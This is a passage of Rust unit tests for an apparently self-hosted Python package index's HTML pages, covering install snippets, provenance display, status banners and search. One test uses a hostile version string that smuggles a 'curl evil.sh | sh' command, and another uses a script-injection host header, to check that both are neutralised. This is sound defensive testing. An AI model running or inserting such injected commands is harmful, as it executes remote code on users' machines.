        assert!(html.find("class=\"psummary\"").unwrap() < html.find("<main").unwrap());
        assert!(html.contains("class=\"psummary-in\""));
        // Install is `uv add` only — no pip / uv pip forms anywhere.
        assert!(html.contains("class=\"phead-install\""));
        assert!(html.contains("uv add --index https://pkgs.example.com/simple/ imaginairy"));
        assert!(!html.contains("uv pip install"));
        assert!(!html.contains("pip install"));
        // Install box: command + attached copy button, no "uv" label.
        assert!(html.contains(
            "<div class=\"install\"><code>uv add --index https://pkgs.example.com/simple/ imaginairy</code><button class=\"copy\""
        ));
        assert!(!html.contains(">uv</span>")); // the old snippet label is gone
                                               // Metadata sidebar sits to the LEFT of the content (pypi.org order).
        assert!(html.find("class=\"pmeta\"").unwrap() < html.find("class=\"pcontent\"").unwrap());
        // Tabbed Navigation: three links → three panels.
        assert!(html.contains("class=\"pcols ptabs\""));
        for tab in ["description", "history", "files"] {
            assert!(html.contains(&format!("data-tab=\"{tab}\"")));
            assert!(html.contains(&format!("id=\"{tab}\"")));
        }
        // Markdown README is rendered (not shown verbatim in a <pre>).
        assert!(html.contains("<div class=\"readme-md\"><h1>imaginAIry</h1>"));
        assert!(html.contains("<strong>readme</strong>"));
        assert!(!html.contains("<pre class=\"readme\">"));
        // Release history links every version to its per-version page.
        assert!(html.contains("href=\"/project/imaginairy/14.3.0/\""));
        assert!(html.contains("href=\"/project/imaginairy/15.0.0/\""));
        // Author-declared metadata is grouped under an explicit, set-apart header
        // so it can't be read as verified (F56). No attestation section here (no
        // provenance passed), and never the bare "Verified details" overclaim.
        assert!(html.contains("<h2>Project links</h2>"));
        assert!(html.contains("<h2>Author-provided details</h2>"));
        assert!(html.contains("Self-declared by the uploader; not verified"));
        assert!(html.contains("class=\"sb-authored\""));
        // The author group's header renders before the author sections it labels.
        assert!(
            html.find("Author-provided details").unwrap() < html.find("Project links").unwrap()
        );
        assert!(!html.contains("Unverified details"));
        assert!(!html.contains("Verified details"));
        // Footer wordmark links to pypiron's PyPI project page.
        assert!(html.contains("href=\"https://pypi.org/project/pypiron/\""));
    }

    #[test]
    fn version_page_pins_install_and_flags_current_release() {
        let m = imaginairy_meta();
        let files = imaginairy_files();
        // A per-version view of 14.3.0.
        let html = project_html(
            &ctx(),
            "imaginairy",
            &files,
            "14.3.0",
            true,
            Some(&m),
            None,
            &[],
            &[],
            &Default::default(),
            &Default::default(),
        );
        // The banner and install snippet pin the selected version.
        assert!(html.contains("<span class=\"pver\">14.3.0</span>"));
        assert!(html.contains("uv add --index https://pkgs.example.com/simple/ imaginairy==14.3.0"));
        // Release history marks 14.3.0 as the current one.
        assert!(html.contains("class=\"release current\""));
        assert!(html.contains("This version"));
        // Download files shows only the selected version's artifacts.
        let dl = &html[html.find("id=\"files\"").unwrap()..];
        assert!(dl.contains("imaginAIry-14.3.0-py3-none-any.whl"));
        assert!(!dl.contains("imaginAIry-15.0.0-py3-none-any.whl"));
    }

    #[test]
    fn shell_injection_version_never_pins_into_runnable_command() {
        // A hostile package stores a version carrying shell metacharacters (wheel
        // filenames aren't PEP 440-validated at upload). The copy-and-run install
        // snippet must not embed it, or a human pasting the command runs the
        // payload. HTML-escaping doesn't help — `;`, `|`, spaces survive it.
        let evil = "1.0.0; curl evil.sh | sh";
        let files = [file(
            "x-1.0.0-py3-none-any.whl",
            evil,
            "2026-01-01T00:00:00Z",
        )];
        let html = project_html(
            &ctx(),
            "x",
            &files,
            evil,
            true,
            None,
            None,
            &[],
            &[],
            &Default::default(),
            &Default::default(),
        );

        // Isolate the install command box (the index-URL field is `install idxbox`).
        let start = html.find("<div class=\"install\"><code>").unwrap();
        let code = &html[start..start + html[start..].find("</code>").unwrap()];
        // No live shell metacharacters, and no injected command, reach the snippet.
        assert!(!code.contains(';'), "snippet carries `;`: {code}");
        assert!(!code.contains('|'), "snippet carries `|`: {code}");
        assert!(
            !code.contains("curl"),
            "snippet carries injected cmd: {code}"
        );
        // It falls back to the unpinned form — name only, no `==` pin.
        assert!(!code.contains("=="), "hostile version was pinned: {code}");
        assert_eq!(
            code,
            "<div class=\"install\"><code>uv add --index https://pkgs.example.com/simple/ x"
        );
        // The version is not lost: it still shows as inert escaped text in the banner.
        assert!(html.contains("<span class=\"pver\">1.0.0; curl evil.sh | sh</span>"));

        // A genuine version on the same path still pins, byte-for-byte as before.
        let good = [file(
            "x-1.0.0-py3-none-any.whl",
            "1.0.0",
            "2026-01-01T00:00:00Z",
        )];
        let ok = project_html(
            &ctx(),
            "x",
            &good,
            "1.0.0",
            true,
            None,
            None,
            &[],
            &[],
            &Default::default(),
            &Default::default(),
        );
        assert!(ok.contains("uv add --index https://pkgs.example.com/simple/ x==1.0.0"));
    }

    fn imaginairy_publisher() -> Publisher {
        Publisher {
            kind: "GitHub".into(),
            repository: Some("brycedrennan/imaginAIry".into()),
            workflow: Some("release.yml".into()),
            environment: Some("pypi".into()),
        }
    }

    #[test]
    fn relayed_provenance_is_attributed_not_claimed_as_verified() {
        // A relayed attestation whose digest could NOT be bound to the served
        // bytes (digest_bound false) must never read as "verified" — it is
        // attributed to the publishing index with a visible not-re-verified
        // caption, and shows no checksum-match cue (F55).
        let m = imaginairy_meta();
        let files = imaginairy_files();
        let prov = Provenance {
            publisher: imaginairy_publisher(),
            digest_bound: false,
            verified_signer: None,
        };
        let html = project_html(
            &ctx(),
            "imaginairy",
            &files,
            "15.0.0",
            false,
            Some(&m),
            Some(("imaginAIry-15.0.0-py3-none-any.whl", &prov)),
            &[],
            &[],
            &Default::default(),
            &Default::default(),
        );
        // The bare "Verified details" overclaim is gone; the section is attributed.
        assert!(!html.contains("Verified details"));
        assert!(html.contains("<h2>Publisher attestation</h2>"));
        // The publisher rows render; the GitHub repo becomes a link.
        assert!(html.contains("<dt>Publisher</dt><dd>GitHub</dd>"));
        assert!(html.contains("href=\"https://github.com/brycedrennan/imaginAIry\""));
        assert!(html.contains("<dt>Workflow</dt><dd>release.yml</dd>"));
        // The honest caption is restored to the rendered page.
        assert!(html.contains("as attested to the publishing index (PyPI)"));
        assert!(html.contains("not re-verified by this server"));
        // With no digest binding, no checksum-match cue is shown.
        assert!(!html.contains("names the checksum of"));
        assert!(!html.contains("class=\"sb-bound\""));
    }

    #[test]
    fn digest_bound_provenance_shows_checksum_match_cue() {
        // When the relayed attestation is bound to the served bytes, the page may
        // honestly say the attestation names this file's checksum — still not a
        // signature check, and still under the attributed heading.
        let m = imaginairy_meta();
        let files = imaginairy_files();
        let prov = Provenance {
            publisher: imaginairy_publisher(),
            digest_bound: true,
            verified_signer: None,
        };
        let html = project_html(
            &ctx(),
            "imaginairy",
            &files,
            "15.0.0",
            false,
            Some(&m),
            Some(("imaginAIry-15.0.0-py3-none-any.whl", &prov)),
            &[],
            &[],
            &Default::default(),
            &Default::default(),
        );
        assert!(html.contains("<h2>Publisher attestation</h2>"));
        assert!(html.contains("class=\"sb-bound\""));
        assert!(
            html.contains("names the checksum of <code>imaginAIry-15.0.0-py3-none-any.whl</code>")
        );
        // Even bound, it is never labelled a bare "Verified" claim.
        assert!(!html.contains("Verified details"));
        assert!(html.contains("not re-verified by this server"));
    }

    #[test]
    fn cryptographically_verified_provenance_shows_cert_identity_not_spoofed_publisher() {
        // The bundle verified, but its UNSIGNED publisher JSON claims a different,
        // spoofed project (brycedrennan/imaginAIry) than the verified certificate
        // (pypa/sampleproject). The page MUST present the cert-derived identity and
        // never the spoofed publisher — the earlier code rendered the publisher
        // field here, which is exactly the fail-open this guards against.
        let m = imaginairy_meta();
        let files = imaginairy_files();
        let prov = Provenance {
            // The unsigned publisher JSON claims an unrelated, attacker-chosen repo.
            publisher: crate::provenance::Publisher {
                kind: "GitHub".into(),
                repository: Some("evilcorp/spoofed-pip".into()),
                workflow: Some("evil.yml".into()),
                environment: None,
            },
            digest_bound: true,
            verified_signer: Some(crate::attest::VerifiedSigner {
                identity:
                    "https://github.com/pypa/sampleproject/.github/workflows/release.yml@refs/heads/main"
                        .into(),
                issuer: Some("https://token.actions.githubusercontent.com".into()),
                source_repo: Some("https://github.com/pypa/sampleproject".into()),
            }),
        };
        let html = project_html(
            &ctx(),
            "imaginairy",
            &files,
            "15.0.0",
            false,
            Some(&m),
            Some(("imaginAIry-15.0.0-py3-none-any.whl", &prov)),
            &[],
            &[],
            &Default::default(),
            &Default::default(),
        );
        // Isolate the attestation section — the author metadata section is separate.
        let start = html.find("<section class=\"sb sb-prov\">").unwrap();
        let sec = &html[start..html[start..].find("</section>").unwrap() + start];
        assert!(sec.contains("class=\"sb-verified\""));
        assert!(sec.contains("Cryptographically verified by this server"));
        assert!(sec.contains("transparency log"));
        // The verified identity shown is the certificate's, not the publisher JSON.
        assert!(sec.contains("https://github.com/pypa/sampleproject"));
        assert!(sec.contains("token.actions.githubusercontent.com"));
        // The spoofed publisher identity appears nowhere — not the repo, not the
        // workflow, not the "Publisher" row the old code rendered from it.
        assert!(!html.contains("evilcorp"));
        assert!(!html.contains("spoofed-pip"));
        assert!(!html.contains("evil.yml"));
        // The claim is scoped: who signed, not that they own the package.
        assert!(sec.contains("not that the signer is the package's rightful owner"));
        // And the weaker relayed cue/caption are gone in this state.
        assert!(!html.contains("not re-verified by this server"));
        assert!(!html.contains("Publisher as attested to the publishing index"));
        // The claim names the one file it was checked on; with no other file in
        // the release there is nothing left unchecked to mention.
        assert!(sec.contains("<code>imaginAIry-15.0.0-py3-none-any.whl</code> has a valid"));
        assert!(!sec.contains("Other files in this release were not checked."));

        // A release with more files says the others were not checked.
        let mut more = files.clone();
        more.push(file(
            "imaginAIry-15.0.0.tar.gz",
            "15.0.0",
            "2026-06-09T00:00:00Z",
        ));
        let html = project_html(
            &ctx(),
            "imaginairy",
            &more,
            "15.0.0",
            false,
            Some(&m),
            Some(("imaginAIry-15.0.0-py3-none-any.whl", &prov)),
            &[],
            &[],
            &Default::default(),
            &Default::default(),
        );
        assert!(html.contains("Other files in this release were not checked."));
    }

    #[test]
    fn non_markdown_readme_is_shown_verbatim() {
        let m = CoreMetadata {
            description: Some("Plain * text & <not> markdown".into()),
            description_content_type: Some("text/plain".into()),
            ..Default::default()
        };
        let files = [file(
            "x-1.0-py3-none-any.whl",
            "1.0",
            "2026-01-01T00:00:00Z",
        )];
        let html = project_html(
            &ctx(),
            "x",
            &files,
            "1.0",
            false,
            Some(&m),
            None,
            &[],
            &[],
            &Default::default(),
            &Default::default(),
        );
        assert!(html.contains("<pre class=\"readme\">"));
        assert!(html.contains("shown unrendered"));
        assert!(html.contains("Plain * text &amp; &lt;not&gt; markdown"));
        assert!(!html.contains("<div class=\"readme-md\">"));
    }

    #[test]
    fn project_page_shows_a_non_active_status_and_its_reason() {
        let page = |status, reason: Option<&str>| {
            project_html(
                &ctx(),
                "imaginairy",
                &[],
                "15.0.0",
                false,
                None,
                None,
                &[],
                &[],
                &Default::default(),
                &crate::status::ProjectStatusDoc {
                    status,
                    reason: reason.map(str::to_string),
                },
            )
        };
        use crate::status::ProjectStatus::{Active, Archived, Quarantined};
        let html = page(Quarantined, Some("incident <42>"));
        assert!(html.contains("This project is quarantined</b>: incident &lt;42&gt;"));
        assert!(html.contains("cannot be installed"));
        assert!(!html.contains("uv add"));
        let html = page(Archived, None);
        assert!(html.contains("This project is archived</b>."));
        assert!(html.contains("uv add"));
        assert!(!page(Active, None).contains("pstatus"));
    }

    #[test]
    fn project_page_without_metadata_still_has_tabs_and_files() {
        let files = [file(
            "x-1.0-py3-none-any.whl",
            "1.0",
            "2026-01-01T00:00:00Z",
        )];
        let html = project_html(
            &ctx(),
            "x",
            &files,
            "1.0",
            false,
            None,
            None,
            &[],
            &[],
            &Default::default(),
            &Default::default(),
        );
        // Tabs always present; description falls back to a placeholder.
        assert!(html.contains("data-tab=\"description\""));
        assert!(html.contains("This release has no project description."));
        assert!(html.contains("No metadata available"));
        assert!(html.contains("uv add --index https://pkgs.example.com/simple/ x"));
        assert!(html.contains("x-1.0-py3-none-any.whl"));
    }

    #[test]
    fn projects_lists_all_without_a_query() {
        let pkgs = vec!["alpha".to_string(), "beta".to_string()];
        let html = projects_html(&ctx(), &pkgs, "");
        assert!(html.contains("href=\"/project/alpha/\""));
        assert!(html.contains("href=\"/project/beta/\""));
        assert!(html.contains("2 hosted"));
        assert!(html.contains("class=\"filter\"")); // the search/filter box
    }

    #[test]
    fn projects_filters_to_substring_matches_and_prefills_the_box() {
        let pkgs = vec![
            "alpha".to_string(),
            "alpha-utils".to_string(),
            "beta".to_string(),
        ];
        let html = projects_html(&ctx(), &pkgs, "ALPHA"); // case-insensitive
        assert!(html.contains("href=\"/project/alpha/\""));
        assert!(html.contains("href=\"/project/alpha-utils/\""));
        assert!(!html.contains("href=\"/project/beta/\""));
        assert!(html.contains("2 matching"));
        assert!(html.contains("value=\"ALPHA\"")); // box pre-filled with query
    }

    #[test]
    fn projects_reports_no_match_but_keeps_the_box() {
        let pkgs = vec!["alpha".to_string()];
        let html = projects_html(&ctx(), &pkgs, "zzz");
        assert!(html.contains("No packages match"));
        assert!(html.contains("value=\"zzz\""));
        assert!(!html.contains("class=\"pkglist\""));
    }

    #[test]
    fn human_duration_picks_the_two_coarsest_units() {
        assert_eq!(human_duration(0), "0s");
        assert_eq!(human_duration(45), "45s");
        assert_eq!(human_duration(125), "2m 5s");
        assert_eq!(human_duration(3 * 3600 + 12 * 60), "3h 12m");
        assert_eq!(human_duration(5 * 86400 + 3 * 3600 + 59 * 60), "5d 3h");
    }

    #[test]
    fn landing_escapes_a_hostile_host_header() {
        let mut c = ctx();
        c.base_url = "https://x\"><script>alert(1)</script>".to_string();
        let html = landing_html(&c, None, None);
        assert!(!html.contains("<script>alert(1)"));
        assert!(html.contains("&lt;script&gt;alert(1)"));
    }

    #[test]
    fn landing_renders_inventory_row_under_header() {
        let inv = Inventory {
            projects: 1234,
            releases: 56789,
            files: 90123,
            bytes: 1_572_864, // 1.5 MB
        };
        let html = landing_html(&ctx(), Some(&inv), None);
        assert!(html.contains("class=\"inv\""));
        assert!(html.contains("<b>1,234</b> projects"));
        assert!(html.contains("<b>56,789</b> releases"));
        assert!(html.contains("<b>90,123</b> files"));
        assert!(html.contains("<b>1.5 MB</b> stored"));
    }

    #[test]
    fn landing_notes_auth_when_reads_gated() {
        let mut c = ctx();
        c.reads_authenticated = true;
        let html = landing_html(&c, None, None);
        assert!(html.contains("reads <b>authenticated</b>"));
        assert!(html.contains("Reads require a credential"));
    }

    #[test]
    fn landing_with_activity_renders_numbers_and_bars() {
        let m = Metrics::new();
        m.record_request(
            crate::metrics::route_group(&axum::http::Method::GET, "/simple/"),
            200,
        );
        m.record_request(
            crate::metrics::route_group(&axum::http::Method::GET, "/files/six/six.whl"),
            200,
        );
        m.record_request(
            crate::metrics::route_group(&axum::http::Method::GET, "/files/six/six.whl"),
            200,
        );
        m.record_download();
        let snap = m.snapshot();
        let top = [("requests".to_string(), 1200u64), ("flask".to_string(), 42)];
        let dash = DashboardData {
            snapshot: &snap,
            cache_hits: 9,
            cache_misses: 1,
            top_downloads: &top,
        };
        let html = landing_html(&ctx(), None, Some(&dash));
        // Index URL still present...
        assert!(html.contains("https://pkgs.example.com/simple/"));
        // ...with the activity panel folded in, under a "Metrics" label.
        assert!(html.contains("class=\"activity\""));
        assert!(html.contains("<h2 class=\"section-label\">Metrics</h2>"));
        assert!(html.contains("Total requests"));
        assert!(html.contains(">Downloads</div>"));
        assert!(html.contains("Files served"));
        assert!(html.contains("90%")); // cache hit rate 9/(9+1)
                                       // The redundant "Packages hosted" tile is gone — registry size lives in
                                       // the inventory row instead.
        assert!(!html.contains("Packages hosted"));
        // The "Most Downloaded Packages" marquee leads, with a link to the full
        // leaderboard; "Top projects" is gone.
        assert!(html.contains("Most Downloaded Packages"));
        assert!(html.contains("href=\"/downloads/\""));
        assert!(html.contains("requests"));
        assert!(!html.contains("Top projects"));
        assert!(html.contains("<svg")); // inline SVG charts
    }

    #[test]
    fn activity_hit_rate_is_dash_when_no_cache_traffic() {
        let snap = Metrics::new().snapshot();
        let dash = DashboardData {
            snapshot: &snap,
            cache_hits: 0,
            cache_misses: 0,
            top_downloads: &[],
        };
        let html = landing_html(&ctx(), None, Some(&dash));
        assert!(html.contains("—"));
        // No download data => the Most Downloaded panel renders nothing.
        assert!(!html.contains("Most Downloaded Packages"));
    }

    #[test]
    fn downloads_page_ranks_packages_and_links_projects() {
        let top = [("requests".to_string(), 1200u64), ("flask".to_string(), 42)];
        let html = downloads_html(&ctx(), &top);
        assert!(html.contains("Most Downloaded Packages"));
        assert!(html.contains("2 packages · last 30 days"));
        assert!(html.contains("class=\"dlboard\""));
        // Ranked busiest first, each linked to its project page, count grouped.
        assert!(html.contains("<a href=\"/project/requests/\">requests</a>"));
        assert!(html.contains("1,200"));
        let req = html.find("requests").expect("requests present");
        let flask = html.find("flask").expect("flask present");
        assert!(req < flask, "busiest package ranks first");
    }

    #[test]
    fn downloads_page_empty_state() {
        let html = downloads_html(&ctx(), &[]);
        assert!(html.contains("No downloads recorded yet."));
        assert!(!html.contains("class=\"dlboard\""));
    }

    #[test]
    fn group_thousands_groups() {
        assert_eq!(group_thousands(0), "0");
        assert_eq!(group_thousands(999), "999");
        assert_eq!(group_thousands(1000), "1,000");
        assert_eq!(group_thousands(1234567), "1,234,567");
    }

    #[test]
    fn truncate_adds_ellipsis_only_when_cut() {
        assert_eq!(truncate("short", 18), "short");
        assert_eq!(truncate("0123456789abcdefghij", 18).chars().count(), 18);
        assert!(truncate("0123456789abcdefghij", 18).ends_with('…'));
    }
}
